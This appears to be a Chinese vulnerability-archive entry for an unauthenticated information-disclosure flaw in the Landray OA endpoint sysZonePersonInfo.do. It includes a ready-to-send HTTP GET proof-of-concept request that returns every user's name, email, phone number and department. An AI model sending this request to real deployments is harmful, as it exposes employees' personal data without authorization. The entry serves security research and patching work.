---
title: 蓝凌OA /sys/zone/sys_zone_personInfo/sysZonePersonInfo.do 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: 蓝凌
product: 蓝凌OA
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/g1SVfUD3nhgPakfEdD7At6b4QXPIx8qc4pHcWt7KAZRjVovqpjicLIn5wyCpuwQkPD4BrBHzz45pPYXsiYkVWPcbvVMdXgsrIbIUQ1fDS6EKlSlnoSIVs1Y
references:
- https://blog.csdn.net/qq_36618918/article/details/135915527
- https://cn-sec.com/archives/2492413.html
- https://blog.csdn.net/v4w5x6/article/details/153158208
- https://www.ddpoc.com/DVB-2023-5590.html
- https://cn-sec.com/archives/2437218.html
- https://blog.csdn.net/weixin_29322553/article/details/158475860
- https://blog.csdn.net/weixin_29324877/article/details/158859472
- https://blog.csdn.net/d3e4f/article/details/154643389
- https://cn-sec.com/archives/2554898.html
---

# 蓝凌OA /sys/zone/sys_zone_personInfo/sysZonePersonInfo.do 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g1SVfUD3nhgPakfEdD7At6b4QXPIx8qc4pHcWt7KAZRjVovqpjicLIn5wyCpuwQkPD4BrBHzz45pPYXsiYkVWPcbvVMdXgsrIbIUQ1fDS6EKlSlnoSIVs1Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：蓝凌OA
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

蓝凌OA（Landray OA）是深圳市蓝凌软件股份有限公司推出的企业级协同办公平台，是国内领先的OA软件厂商之一。该产品涵盖知识管理、流程管理、协同办公、人力资源管理、财务管理等核心业务模块，支持移动办公、智能审批、数据分析等创新功能，广泛应用于政府、金融、制造、能源、交通等国民经济重点行业。蓝凌OA的 /sys/zone/sys_zone_personInfo/sysZonePersonInfo.do 接口存在信息泄露漏洞，未授权攻击者可直接访问该接口获取系统所有人员信息，包括用户名、邮箱、手机号码、姓名、部门、性别等敏感信息，导致严重的信息泄露风险。

## PoC

```http
GET /sys/zone/sys_zone_personInfo/sysZonePersonInfo.do?.js?&method=searchPerson&orderby&ordertype=up&rowsize=5&s_ajax=true HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_蓝凌oa-sys-zone-sys-zone-personinfo-syszonepersoninfo-do-信息泄露漏洞.http`](../../pocs/2026/2026_蓝凌oa-sys-zone-sys-zone-personinfo-syszonepersoninfo-do-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://blog.csdn.net/qq_36618918/article/details/135915527
- https://cn-sec.com/archives/2492413.html
- https://blog.csdn.net/v4w5x6/article/details/153158208
- https://www.ddpoc.com/DVB-2023-5590.html
- https://cn-sec.com/archives/2437218.html
- https://blog.csdn.net/weixin_29322553/article/details/158475860
- https://blog.csdn.net/weixin_29324877/article/details/158859472
- https://blog.csdn.net/d3e4f/article/details/154643389
- https://cn-sec.com/archives/2554898.html
